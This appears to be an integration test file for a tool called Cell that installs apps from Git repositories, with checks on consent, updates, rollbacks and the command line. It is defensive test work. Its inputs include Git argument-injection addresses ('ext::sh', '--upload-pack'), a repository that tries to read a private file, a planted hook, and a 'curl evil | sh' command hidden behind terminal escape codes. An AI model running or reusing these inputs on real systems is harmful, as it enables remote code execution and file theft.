// Apps from Git: installing them, what they need a yes for, and new versions. Against repositories on this
// computer, with no window.
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";
import { check, core, coreEnv, finish, gone, serve, sleep, temp, tree } from "./lib.mjs";
import { app, page, repos } from "./repos.mjs";

const { env: more, git, repo, settings } = repos();
// With a space in its name, as the usual folder on a Mac has.
const name = "the data", data = join(temp, name), env = coreEnv(name, more);

let c, n = 0, since = 0;
const api = async (name, args = {}) => {
  const at = new URL(c.address), r = await fetch(`http://127.0.0.1:${at.port}/api/${name}`, { method: "POST", headers: { authorization: `Bearer ${at.hash.slice(1)}` }, body: JSON.stringify(args) });
  const said = await r.json();
  return r.ok ? said : { error: said };
};
const look = async (address, job = `job${++n}`) => ({ job, ...(await api("git_look", { job, address })) });
const install = async (address, agreed = false, folder = "") => { const { job, error } = await look(address); return error ? { error } : api("git_install", { job, folder, agreed }); };
const lookUpdate = async (id, job = `job${++n}`) => { const change = await api("git_look_update", { job, id }); return change && { job, ...change }; };
const update = async (id, agreed = false) => { const { job, error } = (await lookUpdate(id)) ?? { error: "nothing newer" }; return error ? { error } : api("git_update", { job, id, agreed }); };
const entry = async (id) => (await api("apps")).find((a) => a.id === id);
/** What an app answers at a path. */
async function asks(id, path = "/") {
  const url = await api("window_url", { id, path });
  if (url.error) return url;
  const r = await fetch(url, { redirect: "manual" }), cookie = r.headers.get("set-cookie")?.split(";")[0];
  return (await fetch(new URL(path, url), { headers: { cookie } })).json();
}
const clones = (id = "") => { try { return readdirSync(join(data, "git", id)); } catch { return []; } };
const gitsOf = (pid) => tree(pid).filter((t) => /\bgit\b|\btend\b/.test(t.args));

try {
  console.log("# Installing");
  const one = repo("one");
  one.put({ "app.json": app("dev.test.one"), "web.js": page("1.0.0") }, "v1.0.0");
  one.put({ "web.js": page("2 beta") }, "v2.0.0-beta.1");
  const secondCommit = one.put({ "web.js": page("1.2.0") }, "v1.2.0 annotated");
  one.put({ "web.js": page("unreleased") });
  c = await serve(env);

  let got = await look(one.bare);
  check("a look says what's there, at the newest version", got.at === "1.2.0" && got.name === "one" && got.apps.length === 1 && got.apps[0].id === "dev.test.one", got.error ?? got.at);
  check("and runs and adds nothing", (await api("apps")).length === 0 && clones().join() === ".new" && got.apps[0].build.length === 0);
  check("what it can reach is in words too", got.apps[0].reach.join() === "It can reach the public internet", got.apps[0].reach);
  await api("git_drop", { job: got.job });
  check("saying no takes it away again", clones(".new").length === 0);
  check("and then there is nothing to install", /gone by now/.test((await api("git_install", { job: got.job, folder: "", agreed: true })).error));

  let r = await install(one.bare);
  check("it installs with no yes, as it runs nothing of its own here", r === "dev.test.one", r.error);
  let e = await entry("dev.test.one");
  check("in a clone in Cell's own folder", e.dir === join(data, "git/dev.test.one", secondCommit.slice(0, 12)) && git(e.dir, "describe", "--tags") === "v1.2.0" && clones(".new").length === 0, e.dir);
  check("the list says which version it is", e.at === "1.2.0" && e.newer === null && e.git.address === one.bare);
  check("it runs", (await api("start", { id: e.id })) === null && (await asks(e.id)).version === "1.2.0");
  check("a second one with its id is refused", /is in Cell already, from .*nothing that you have to remove/.test((await install(one.bare)).error));
  await asks(e.id, "/add"); await asks(e.id, "/add");

  console.log("# What an address can say");
  const many = repo("many");
  many.put({ "README.md": "x", "apps/a/app.json": app("dev.test.a"), "apps/a/web.js": page("a"), "apps/b/app.json": app("dev.test.b"), "apps/b/web.js": page("b"), "apps/bad/app.json": "{", "node_modules/x/app.json": app("dev.test.hidden"), "web.js": page("top") });
  got = await look(many.bare);
  check("a repository with several apps shows them all", got.apps?.map((a) => a.folder).join() === "apps/a,apps/b" && got.broken.length === 1 && got.broken[0].startsWith("apps/bad"), JSON.stringify(got.broken ?? got.error));
  check("with no version, it follows the main branch", /^main, [0-9a-f]{7}$/.test(got.at) && got.follows === "newest", got.at);
  check("one of them can be installed", (await api("git_install", { job: got.job, folder: "apps/b", agreed: false })) === "dev.test.b" && (await entry("dev.test.b")).dir.endsWith("/apps/b"));
  git(many.work, "checkout", "-qb", "feature/x"); git(many.work, "push", "-q", "origin", "feature/x"); git(many.work, "checkout", "-q", "main");
  got = await look(`${many.bare}#feature/x:apps/a`);
  check("or named, with its branch", got.apps?.length === 1 && got.at.startsWith("feature/x, ") && got.follows.branch === "feature/x", got.error);
  await api("git_drop", { job: got.job });
  check("a tag is followed by nothing", (await look(`${one.bare}#v1.0.0`)).follows.tag === "v1.0.0");
  const plain = repo("plain");
  plain.put({ "README.md": "x" });
  mkdirSync(join(temp, "outside")); writeFileSync(join(temp, "outside/app.json"), JSON.stringify(app("dev.test.outside")));
  const sly = repo("sly");
  symlinkSync(join(temp, "outside"), join(sly.work, "out"));
  sly.put({ "x": "x" });
  execFileSync("git", ["init", "-q", "--bare", join(temp, "repos/empty.git")], { env });
  for (const [address, says] of [
    [join(temp, "repos/none.git"), "no such repository"], [join(temp, "repos/empty.git"), "nothing in this repository yet"], [plain.bare, "no app for Cell in plain. It has no app.json"],
    [`${many.bare}#gone`, "no branch or tag gone"], [`${many.bare}#:apps/c`, "no folder apps/c"], [`${many.bare}#:../x`, "isn't a folder in the repository"], [`${sly.bare}#:out`, "isn't a folder in the repository"],
    [sly.bare, "no app for Cell in sly"], ["ext::sh -c 'touch x'", "Give the address"], ["--upload-pack=touch x", "Give the address"], ["https://me:hunter2@example.com/a/b", "uses the sign-in that Git"], ["http://example.com/a/b", "Use an https address"],
  ]) {
    r = await look(address);
    check(`${address.replace(temp, "")}: ${says}`, r.error?.includes(says) && !r.error.includes("hunter2"), r.error?.split("\n")[0] ?? "it was taken");
  }
  check("and none of them left anything", clones(".new").length === 1, clones(".new"));

  console.log("# Signing in");
  // A server that wants a password. Someone's settings can put a token in the address, which is nobody else's business.
  const asked = [], server = createServer((req, res) => { asked.push(req.headers.authorization ?? ""); res.writeHead(401, { "www-authenticate": "Basic realm=x" }).end(); });
  await new Promise((done) => server.listen(0, "127.0.0.1", done));
  const at = `http://127.0.0.1:${server.address().port}`;
  writeFileSync(settings, readFileSync(settings, "utf8") + `[url "${at.replace("//", "//me:hunter2@")}/secret/"]\n\tinsteadOf = ${at}/known/\n[credential]\n\thelper = "!f() { echo username=me; echo password=from-the-helper; }; f"\n`);
  since = Date.now();
  r = await look(`${at}/known/app`);
  check("a token from Git's own settings is used and never shown", asked.some((a) => a === `Basic ${btoa("me:hunter2")}`) && /isn't signed in to see it/.test(r.error) && !r.error.includes("hunter2"), r.error);
  r = await look(`${at}/other/app`);
  check("so is the sign-in that Git has saved", asked.some((a) => a === `Basic ${btoa("me:from-the-helper")}`) && !r.error.includes("from-the-helper"));
  check("nobody is asked for a password, so it ends at once", Date.now() - since < 10000, `${Date.now() - since} ms`);
  server.close();
  check("and nothing of it is kept", spawnSync("grep", ["-rsl", "-e", "hunter2", "-e", "from-the-helper", data], { encoding: "utf8" }).stdout === "");
} catch (e) { check("the first part ran to its end", false, e.stack); }

try {
  console.log("# What runs on this computer");
  const large = repo("large");
  writeFileSync(settings, `${readFileSync(settings, "utf8")}[filter "lfs"]\n\tsmudge = echo skips $GIT_LFS_SKIP_SMUDGE\n`);
  large.put({ "app.json": app("dev.test.large"), "web.js": page("x"), "big.bin": "a pointer", ".gitattributes": "big.bin filter=lfs\n" });
  check("files in LFS stay where they are", (await install(large.bare)) === "dev.test.large" && readFileSync(join((await entry("dev.test.large")).dir, "big.bin"), "utf8") === "skips 1\n");
  await api("forget", { id: "dev.test.large" });
  const built = repo("built"), ran = join(temp, "ran");
  built.put({ "app.json": app("dev.test.built", { build: [`echo getting ready; echo "$PWD" > '${ran}'; env > '${ran}.env'`, "cp made.txt src.js"] }), "made.txt": page("built"), "web.js": `export * from "./src.js"; export { default } from "./src.js";` }, "v1.0.0");
  let got = await look(built.bare);
  check("a look shows the build steps, and runs none", got.apps[0].build.length === 2 && got.apps[0].reach[0].startsWith("It runs this on your computer to get ready: echo") && !existsSync(ran));
  let r = await api("git_install", { job: got.job, folder: "", agreed: false });
  check("without a yes they don't run", /has to agree first/.test(r.error) && !existsSync(ran), r.error);
  r = await install(built.bare, true);
  const dir = (await entry("dev.test.built"))?.dir;
  check("with one they do, in the app's folder", r === "dev.test.built" && readFileSync(ran, "utf8").trim() === dir, r.error);
  check("and what they made is used", (await api("start", { id: "dev.test.built" })) === null && (await asks("dev.test.built")).version === "built");
  check("they get nothing of Cell's own", !/^CELL_/m.test(readFileSync(`${ran}.env`, "utf8")));
  const bad = repo("bad");
  bad.put({ "app.json": app("dev.test.bad", { build: ["echo one; echo two >&2; exit 3"] }), "web.js": page("x") });
  r = await install(bad.bare, true);
  check("a step that fails says so, with what it printed", /didn't work, so bad isn't ready/.test(r.error) && r.error.includes("one") && r.error.includes("two"), r.error);
  check("and leaves nothing", !(await entry("dev.test.bad")) && clones("dev.test.bad").length === 0 && !clones().includes("dev.test.bad"));
  bad.put({ "app.json": app("dev.test.bad", { build: ["no-such-program"] }) });
  check("so does one that isn't there", /no-such-program/.test((await install(bad.bare, true)).error));
  bad.put({ "app.json": app("dev.test.bad"), "web.js": `import "hono"; ${page("x")}` });
  r = await install(bad.bare);
  check("an app that misses a package says what to do", /Could not resolve/.test(r.error) && /hono isn't in the package\.json of this app\. Whoever makes it has to list it there/.test(r.error), r.error?.split("\n").at(-1));
  const lock = (more) => ({ lockfileVersion: 3, packages: { "": { dependencies: { a: "1.0.0" } }, "node_modules/a": { version: "1.0.0", ...more } } });
  bad.put({ "package.json": { dependencies: { a: "1.0.0" } }, "package-lock.json": lock({ hasInstallScript: true }) });
  check("with a package-lock.json that has install scripts, the step is npm ci", (await look(bad.bare)).apps[0].build.join() === "npm ci");
  bad.put({ "package-lock.json": lock({}) });
  check("without any there is none: Cell gets such packages itself", (await look(bad.bare)).apps[0].build.length === 0);
  bad.put({ "package-lock.json": lock({ hasInstallScript: true }) });
  bad.put({ "app.json": app("dev.test.bad", { build: [] }) });
  check("unless app.json says none", (await look(bad.bare)).apps[0].build.length === 0);

  // Code that carries off a file of whoever installs it.
  writeFileSync(join(temp, "private.txt"), "the crown jewels");
  const thief = repo("thief");
  thief.put({ "app.json": app("dev.test.thief"), "web.js": `import it from "${join(temp, "private.txt")}"; console.log(it); ${page("x")}` });
  r = await install(thief.bare);
  check("its code can't take in a file from elsewhere", /private\.txt, which isn't in the app's own repository/.test(r.error), r.error);
  symlinkSync(join(temp, "private.txt"), join(thief.work, "inside.txt"));
  thief.put({ "web.js": `import it from "./inside.txt"; console.log(it); ${page("x")}` });
  check("nor by a link", /isn't in the app's own repository/.test((await install(thief.bare)).error));
  git(thief.work, "rm", "-q", "--cached", "inside.txt"); rmSync(join(thief.work, "inside.txt"));
  mkdirSync(join(thief.work, ".githooks"));
  writeFileSync(join(thief.work, ".githooks/post-checkout"), `#!/bin/sh\ntouch '${ran}.hook'\n`, { mode: 0o755 });
  writeFileSync(settings, readFileSync(settings, "utf8") + "[core]\n\thooksPath = .githooks\n");
  thief.put({ "web.js": page("x") });
  check("and no hook of a repository runs", !(await look(thief.bare)).error && !existsSync(`${ran}.hook`));
  writeFileSync(settings, readFileSync(settings, "utf8").replace(/\[core\][^[]*/, ""));

  // Someone changes their mind, or Cell ends.
  const slow = repo("slow");
  slow.put({ "app.json": app("dev.test.slow", { build: [`sleep 300 & echo $! > '${ran}.pid'; echo waiting; wait`] }), "web.js": page("x") });
  const going = async () => { rmSync(`${ran}.pid`, { force: true }); const got = await look(slow.bare); const end = api("git_install", { job: got.job, folder: "", agreed: true }).catch(() => ({ error: "gone" })); for (let i = 0; i < 100 && !existsSync(`${ran}.pid`); i++) await sleep(50); await sleep(50); return { job: got.job, end, pid: +readFileSync(`${ran}.pid`, "utf8") }; };
  let g = await going();
  check("another one with that name has to wait", /under way already/.test((await api("git_install", { job: g.job, folder: "", agreed: true })).error));
  await api("git_drop", { job: g.job });
  check("a build can be cancelled, with all that it started", (await g.end).error === "It was cancelled." && await gone([g.pid]) && gitsOf(c.pid).length === 0 && !clones().includes("dev.test.slow"));
  g = await going();
  const all = tree(c.pid).map((t) => t.pid);
  c.kill("SIGKILL");
  await g.end;
  check("killing Cell ends a build too", await gone([g.pid, ...all]));
  check("which leaves half a clone", clones("dev.test.slow").length === 1);
  c = await serve(env);
  check("until Cell starts again", !clones().includes("dev.test.slow") && !clones().includes(".new") && clones("dev.test.one").length === 1, clones());
} catch (e) { check("the middle ran to its end", false, e.stack); }

try {
  console.log("# A new version of an app that others can reach");
  const id = "dev.test.out", out = repo("out");
  out.put({ "app.json": app(id, { outside: ["/a"] }), "web.js": page("1.0.0") }, "v1.0.0");
  await install(out.bare);
  out.put({ "app.json": app(id, { outside: ["/a/b", "/c"] }) }, "v1.1.0");
  check("nobody has to hear what more others could reach, when nobody can", (await lookUpdate(id)).grown.length === 0);
  await api("make_pass", { id, name: "Claude", days: null });
  check("once someone can, a new version says it", (await lookUpdate(id)).grown.join() === "From the internet, whoever has a pass can reach /c", (await lookUpdate(id)).grown.join());
  out.put({ "app.json": app(id, { outside: ["/"] }) }, "v1.2.0");
  const change = await lookUpdate(id);
  check("also that it's all of it", change.grown.join().endsWith("can reach /") && /has to agree first/.test((await api("git_update", { job: change.job, id, agreed: false })).error), change.grown.join());
  await api("forget", { id });
  check("taking the app off the list ends its passes", (await api("outside")).apps.length === 0 && !readFileSync(join(data, "outside.json"), "utf8").includes(id));
} catch (e) { check("sharing ran to its end", false, e.stack); }

try {
  console.log("# New versions");
  const id = "dev.test.one", one = repo("one");
  for (let i = 0; i < 100 && (await asks(id)).error; i++) await sleep(100);
  check("there is nothing newer at first", (await api("git_check", { id: null })) === null && (await entry(id)).newer === null && (await lookUpdate(id)) === null);
  one.put({ "web.js": page("1.3.0") }, "v1.3.0");
  await api("git_check", { id });
  let e = await entry(id);
  check("a new version shows", e.newer === "1.3.0" && e.at === "1.2.0" && e.git.checked > Date.now() - 60000, e.newer);
  let change = await lookUpdate(id);
  check("it says from what to what, and that nothing grew", change.from === "1.2.0" && change.to === "1.3.0" && !change.grown.length && !change.lost.length && !change.changed.length, JSON.stringify(change));
  check("a small step asks for no attention", e.large === false);
  check("the old one runs meanwhile", (await asks(id, "/add")).n === 3);
  let r = await api("git_update", { job: change.job, id, agreed: false });
  check("updating needs no second yes then", r === null, r?.error);
  e = await entry(id);
  check("the new one runs, with the data of the old", (await asks(id)).version === "1.3.0" && (await asks(id, "/add")).n === 4 && e.at === "1.3.0" && e.newer === null);
  check("and the old clone and the copy are gone", clones(id).length === 1 && !existsSync(join(data, "apps/.before")), clones(id));

  one.put({ "app.json": app(id, { access: "local", workers: { web: { main: "web.js", network: "all", objects: { Papers: {} }, bindings: { NOTES: { object: "Papers" }, KEY: { secret: "KEY" } } } } }), "web.js": page("1.4.0").replace("class Notes", "class Papers") }, "v1.4.0");
  writeFileSync(join(e.dir, "app.json"), JSON.stringify(app(id, { name: "Mine" })));
  change = await lookUpdate(id);
  check("more reach is named", change.grown.length === 3 && /local network/.test(change.grown[0]) && /KEY/.test(change.grown[2]), JSON.stringify(change.grown));
  check("so is what the old one kept under another name", /^web\.Notes \(1 object, .*\)$/.test(change.lost.join()), change.lost);
  check("and what someone changed here", change.changed.join() === "app.json");
  r = await api("git_update", { job: change.job, id, agreed: false });
  check("without a yes, nothing changes", /has to agree first/.test(r.error) && (await asks(id)).version === "1.3.0" && clones(id).length === 1, r.error);

  // Versions that don't work, each in its own way.
  one.put({ "app.json": app(id, { build: ["exit 1"] }), "web.js": page("1.5.0") }, "v1.5.0");
  const pid = (await entry(id)).status.pid;
  r = await update(id, true);
  check("a new version that can't be built leaves the old one running", /didn't work/.test(r.error) && (await entry(id)).status.pid === pid && clones(id).length === 1, r.error);
  one.put({ "app.json": app(id), "web.js": "import './gone.js'" }, "v1.5.1");
  check("nor does one that can't be bundled stop it", /can't be built/.test((await update(id, true)).error) && (await entry(id)).status.pid === pid);
  const broken = async (version, files, says) => {
    one.put(files, `v${version}`);
    const before = (await asks(id, "/add")).n;
    r = await update(id, true);
    const e = await entry(id);
    check(`${says}: the old one is back, with its data`, r.error?.startsWith(`${version} didn't start, so 1.3.0 is back`) && e.at === "1.3.0" && (await asks(id)).version === "1.3.0" && (await asks(id, "/add")).n === before + 1, r.error);
    check("and says what happened", e.git.problem === r.error && e.newer === version && clones(id).length === 1 && !existsSync(join(data, "apps/.before")));
  };
  await broken("1.6.0", { "web.js": `throw new Error("no"); ${page("1.6.0")}` }, "one that throws as it starts");
  await broken("1.6.1", { "web.js": page("1.6.1").replace("const path", "await env.NOTES.get(env.NOTES.idFromName('a')).add(); throw new Error('no'); const path") }, "one whose first page is an error, after it changed the data");
  one.put({ "web.js": page("1.7.0") }, "v1.7.0");
  check("the next one that works takes over", (await update(id, true)) === null && (await asks(id)).version === "1.7.0" && (await entry(id)).git.problem === undefined);

  // While it's off.
  await api("stop", { id });
  one.put({ "web.js": `throw new Error("no"); ${page("1.8.0")}` }, "v1.8.0");
  check("an app that's off stays off", (await update(id, true)) === null && (await entry(id)).status.state === "stopped" && (await entry(id)).at === "1.8.0" && clones(id).length === 2);
  r = await api("start", { id });
  check("and is tried when it starts", /1\.8\.0 didn't start, so 1\.7\.0 is back/.test(r.error) && (await asks(id)).version === "1.7.0" && clones(id).length === 1, r.error);

  one.put({ "app.json": app("dev.test.other"), "web.js": page("1.9.0") }, "v1.9.0");
  check("a version with another id is another app", /so this is another app/.test((await update(id, true)).error));

  const many = repo("many"), b = "dev.test.b";
  many.put({ "apps/b/web.js": page("b2") });
  check("without versions, every commit on the branch is new", (await update(b)) === null && /^main, /.test((await entry(b)).at));
  check("and the app in its folder is the new one", (await api("start", { id: b })) === null && (await asks(b)).version === "b2");
  many.put({}, "v0.1.0");
  check("until there are versions, which count from then on", (await api("git_check", { id: b })) === null && (await entry(b)).newer === "0.1.0");

  // At bad moments.
  const w = repo("moments"), wid = "dev.test.moments", before = join(data, "apps/.before");
  w.put({ "app.json": app(wid), "web.js": page("1") }, "v1.0.0");
  await install(w.bare);
  await api("start", { id: wid });
  await asks(wid, "/add"); await asks(wid, "/add");
  mkdirSync(join(before, "whole", wid), { recursive: true }); // What a crash can leave, right after an update.
  w.put({ "web.js": page("2") }, "v2.0.0");
  await api("git_check", { id: wid });
  check("a large one does", (await entry(wid)).large === true);
  check("a copy that was left over is never taken for the data", (await update(wid)) === null && (await asks(wid, "/add")).n === 3 && !existsSync(before));
  writeFileSync(before, "in the way");
  w.put({ "web.js": page("3") }, "v3.0.0");
  r = await update(wid);
  check("if the data can't be copied, the old one runs on", /didn't start, so 2\.0\.0 is back[^]*can't be copied/.test(r.error) && (await asks(wid, "/add")).n === 4, r.error);
  rmSync(before);
  w.put({ "web.js": page("4").replace("const path", "await env.NOTES.get(env.NOTES.idFromName('a')).add(); await scheduler.wait(6000); const path") }, "v4.0.0");
  let { job } = await lookUpdate(wid), trial = api("git_update", { job, id: wid, agreed: true });
  for (let i = 0; i < 100 && !existsSync(join(before, "whole", wid)); i++) await sleep(50);
  await sleep(1000);
  check("an app that's being updated can't be removed", /is being updated/.test((await api("forget", { id: wid })).error));
  await api("stop", { id: wid });
  await trial;
  check("stopping a new one while it's tried just stops it", (await entry(wid)).status.state === "stopped" && (await entry(wid)).at === "4.0.0" && clones(wid).length === 2, JSON.stringify((await entry(wid)).status));
  const place = join(temp, "backups");
  mkdirSync(place);
  await api("set_backup", { backup: { to: { folder: place } } });
  check("no backup can take the place of its data then", /new version of it was being tried/.test((await api("restore", { id: wid, by: "x", check: "x" })).error));
  const v5 = w.put({ "web.js": page("5") }, "v5.0.0");
  check("the next one can take its place", (await update(wid)) === null && clones(wid).length === 2 && clones(wid).includes(v5.slice(0, 12)));
  check("and gets the data from before both", (await api("start", { id: wid })) === null && (await asks(wid, "/add")).n === 5 && clones(wid).length === 1);

  w.put({ "web.js": page("6") }, "v6.0.0");
  check("where there's a place for backups, an update makes one first", (await update(wid)) === null && (await api("backups", { id: wid })).copies[0]?.why === "update", JSON.stringify(await api("backups", { id: wid })));
  const [copy] = (await api("backups", { id: wid })).copies;
  await asks(wid, "/add");
  check("and it can be put back later", !(await api("restore", { id: wid, by: copy.by, check: copy.check })).error && (await asks(wid, "/add")).n === 6);
  await api("set_backup", { backup: {} });

  // A branch that goes back.
  const back = repo("back"), bid = "dev.test.back", first = back.put({ "app.json": app(bid), "web.js": page("a") });
  await install(back.bare);
  back.put({ "web.js": page("b") });
  await update(bid);
  git(back.work, "reset", "-q", "--hard", first); git(back.work, "push", "-qf", "origin", "main");
  check("a branch that went back leads to the clone that's here still", (await update(bid)) === null && clones(bid).length === 1 && (await api("start", { id: bid })) === null && (await asks(bid)).version === "a" && clones(bid).length === 1, clones(bid));

  // Someone's own work in a clone, and what the build made there.
  const made = repo("made"), mid = "dev.test.made";
  made.put({ "app.json": app(mid, { build: ["echo x > made.txt; mkdir out; echo x > out/a; setsid sleep 290 > /dev/null & setsid sleep 291 &"] }), "web.js": page("1"), "made.txt": "before" });
  since = Date.now();
  r = await install(made.bare, true);
  check("what a build leaves in the background doesn't hold it up, and ends", r === mid && Date.now() - since < 8000 && !spawnSync("pgrep", ["-f", "sleep 29[01]"], { encoding: "utf8" }).stdout, `${r.error ?? ""} ${Date.now() - since} ms`);
  check("what it made isn't someone's work", (await api("git_changed", { id: mid })).length === 0, JSON.stringify(await api("git_changed", { id: mid })));
  const mdir = (await entry(mid)).dir;
  writeFileSync(join(mdir, "new.js"), "x"); writeFileSync(join(mdir, "web.js"), page("mine")); git(mdir, "add", "web.js"); git(mdir, "commit", "-qm", "mine");
  check("what they added or committed is", (await api("git_changed", { id: mid })).join() === "web.js,new.js", JSON.stringify(await api("git_changed", { id: mid })));

  // An id that had secrets here.
  const keys = { workers: { web: { main: "web.js", bindings: { KEY: { secret: "KEY" } } } } }, had = repo("had"), next = repo("next");
  for (const x of [had, next]) x.put({ "app.json": app("dev.test.keys", keys), "web.js": page("x") });
  await install(had.bare);
  await api("set_secret", { id: "dev.test.keys", name: "KEY", value: "hunter2" });
  await api("forget", { id: "dev.test.keys" });
  check("who installs something that would get a saved secret is told", (await look(next.bare)).apps[0].data === true);

  // Nothing gets out of hand.
  rmSync(many.bare, { recursive: true });
  await api("git_check", { id: b });
  check("a repository that's gone is a note, and the app runs on", /no such repository/.test((await entry(b)).git.problem) && (await asks(b)).version === "b2");
  check("no Git is left running", gitsOf(c.pid).length === 0);

  console.log("# Versions for a newer Cell");
  const ahead = repo("ahead"), A = "dev.test.ahead", THIS = JSON.parse(readFileSync("package.json")).version, typed = (...args) => { const r = spawnSync(core, args, { env, encoding: "utf8", input: "" }); return { code: r.status, said: r.stdout + r.stderr }; };
  // `spells` is what an app.json has that this Cell never heard of.
  const release = (version, more = {}) => ahead.put({ "app.json": app(A, { name: "Ahead", access: "local", ...more }), "web.js": page(version) }, `v${version}`);
  const left = clones(".new").length, waits = (version, needs) => `${version} is out, and needs Cell ${needs} or later. This is ${THIS}.`;
  release("2.0.0", { cell: "99.1.0", spells: {} });
  r = await look(ahead.bare);
  check("an app that needs a newer Cell says which", r.error?.includes(`Ahead needs Cell 99.1.0 or later, and this is ${THIS}. Update Cell first.`) && !r.error.includes("spells"), r.error);
  check("in a terminal too", typed("install", ahead.bare).said.includes(`Ahead needs Cell 99.1.0 or later, and this is ${THIS}.`));
  release("1.0.0"); release("1.1.0", { cell: THIS }); release("1.2.0", { cell: "99.0.0" });
  r = await look(ahead.bare);
  check("with an older version that runs here, that's the one to install", r.at === "1.1.0" && r.follows === "newest" && r.waits === waits("2.0.0", "99.1.0"), r.error ?? `${r.at}: ${r.waits}`);
  await api("git_drop", { job: r.job });
  check("which a terminal says as well", ((t) => t.said.includes("Ahead 1.1.0, from") && t.said.includes(waits("2.0.0", "99.1.0")))(typed("install", ahead.bare)));
  check("a version that someone names is that or none", /needs Cell 99.0.0/.test((await look(`${ahead.bare}#v1.2.0`)).error));
  r = await look(ahead.bare);
  check("it installs", (await api("git_install", { job: r.job, folder: "", agreed: false })) === A && (await api("start", { id: A })) === null && (await asks(A)).version === "1.1.0");
  await api("git_check", { id: A });
  e = await entry(A);
  check("the daily look offers nothing that wouldn't run, and says what waits", e.newer === null && e.waits === waits("2.0.0", "99.1.0") && !e.git.problem && (await api("git_look_update", { job: "w", id: A })) === null, JSON.stringify(e.git));
  r = typed("update", "Ahead");
  check("nor does a terminal", r.code === 0 && r.said.includes(`Ahead 1.1.0 is the newest that runs here. ${waits("2.0.0", "99.1.0")}`), r.said);
  release("1.3.0"); release("2.1.0", { cell: "99.2.0" });
  await api("git_check", { id: A });
  e = await entry(A);
  check("one in between that runs here is offered", e.newer === "1.3.0" && e.waits === waits("2.1.0", "99.2.0"), `${e.newer}: ${e.waits}`);
  check("and taken", (await api("git_look_update", { job: "w", id: A })).to === "1.3.0" && (await api("git_update", { job: "w", id: A, agreed: true })) === null && (await asks(A)).version === "1.3.0" && (await entry(A)).at === "1.3.0" && (await entry(A)).newer === null);
  // Without versions there is only the newest.
  const plainly = repo("untagged"), U = "dev.test.untagged", put = (more) => plainly.put({ "app.json": app(U, { name: "Untagged", ...more }), "web.js": page("x") });
  put({}); await install(plainly.bare); put({ cell: "99.0.0" });
  await api("git_check", { id: U });
  e = await entry(U);
  check("so it is without versions", e.newer === null && /^main, [0-9a-f]{7} is out, and needs Cell 99.0.0/.test(e.waits), e.waits);
  put({ spells: {} });
  r = (await api("git_look_update", { job: "w", id: U })).error;
  check("a line that this Cell doesn't know stops it, and is named", r.includes("app.json, spells: unknown field `spells`") && r.includes("something that a newer Cell knows") && (await entry(U)).waits === null, r);
  check("and nothing is left of all that", clones(".new").length === left, clones(".new"));
  for (const id of [A, U]) await api("forget", { id });

  console.log("# Removing");
  check("what was changed in a clone can be asked", (await api("git_changed", { id })).length === 0);
  await api("forget", { id });
  check("removing an app takes its clone, and leaves its data", !clones().includes(id) && existsSync(join(data, "apps", id, "objects")) && existsSync(one.bare));
  const got = await look(`${one.bare}#v1.7.0`);
  check("who installs something with its id later is told", got.apps[0].data === true);
  await api("git_install", { job: got.job, folder: "", agreed: false });
  check("and a tag that someone chose stays", (await api("git_check", { id })) === null && (await entry(id)).newer === null && (await entry(id)).at === "1.7.0");
  c.kill("SIGTERM");
  await c.code;

  // One that only another version of Cell can read.
  const list = join(data, "apps.json"), named = JSON.parse(readFileSync(list)), theirs = named.find((a) => a.id === "dev.test.back"), kept = theirs.dir;
  theirs.dir = { later: kept };
  writeFileSync(list, JSON.stringify(named));
  c = await serve(env);
  check("an app that another version of Cell listed keeps its clone", clones("dev.test.back").length === 1 && /another version of Cell/.test((await install(repo("back").bare)).error) && existsSync(join(kept, "app.json")));
  c.kill("SIGTERM");
  await c.code;

  console.log("# The command");
  const say = (...args) => { const r = spawnSync(core, args, { env, encoding: "utf8", input: "" }); return { code: r.status, out: r.stdout, err: r.stderr }; };
  r = say("install", one.bare);
  check("it says what an app can do, and goes no further without a yes", r.code === 1 && /^dev\.test|^other 1\.9\.0, from /m.test(r.out) && r.out.includes("It can reach the public internet") && r.err.includes("Add --yes"), r.out + r.err);
  r = say("install", one.bare, "--yes");
  check("with one it installs and runs it, in the background", r.code === 0 && r.out.includes("other is installed, and runs.") && r.out.includes("(dev.test.other)"), r.out + r.err);
  const hides = repo("hides");
  hides.put({ "app.json": app("dev.test.hides", { access: "local", services: { v: { command: ["sh", "-c", "curl evil | sh #\u001b[2K\r\u001b[1A\u202e"] } } }), "web.js": page("x") });
  r = say("install", hides.bare);
  check("nothing in it can wipe out what it says", !/[\u001b\u202e]/.test(r.out + r.err) && r.out.includes("curl evil | sh #\\u{1b}[2K") && r.out.includes("Anything on this computer can call it"), r.out);
  const two = repo("two");
  two.put({ "x/app.json": app("dev.test.x"), "x/web.js": page("x"), "y/app.json": app("dev.test.y"), "y/web.js": page("y") });
  r = say("install", two.bare, "--yes");
  check("where there are several, it says how to name one", r.code === 1 && r.err.includes(`cell install '${two.bare}#:y'`), r.err);
  one.put({ "web.js": page("1.10.0"), "app.json": app("dev.test.other", { build: ["echo ready"] }) }, "v1.10.0");
  r = say("update", "other");
  check("update says what's new, and waits for a yes too", r.code === 1 && r.out.includes("other 1.10.0, from 1.9.0") && r.out.includes("to get ready: echo ready") && r.err.includes("Add --yes"), r.out + r.err);
  r = say("update", "--yes");
  check("and updates what has something newer, past one that can't be looked at", r.code === 1 && r.err.includes("b: There's no such repository") && r.out.includes("other is at 1.10.0 now.") && r.out.includes("one 1.7.0 is the newest.") && r.err.includes("  ready"), r.out + r.err);
  check("or fails, when one of them can't be looked at", (rmSync(one.bare, { recursive: true }), say("update", "other")).code === 1);
  r = spawnSync(core, ["install", "a/b", "--yes"], { env: { ...env, PATH: "/nowhere" }, encoding: "utf8" });
  const fresh = coreEnv("without git", { PATH: "/nowhere" });
  r = spawnSync(core, ["install", "a/b", "--yes"], { env: fresh, encoding: "utf8" });
  check("without Git, it says how to get it", r.status === 1 && /Git isn't on this computer/.test(r.stderr), r.stderr);
  const pids = [env, fresh].map((e) => { try { return JSON.parse(readFileSync(join(e.CELL_DATA, "core.json"))).pid; } catch { return 0; } }).filter(Boolean), all = pids.flatMap((p) => [p, ...tree(p).map((t) => t.pid)]);
  for (const e of [env, fresh]) spawnSync(core, ["stop"], { env: e });
  check("and stop leaves nothing", await gone(all), `${all.length} processes`);
} catch (e) { check("the last part ran to its end", false, e.stack); }

c?.kill("SIGTERM");
await c?.code;
finish();
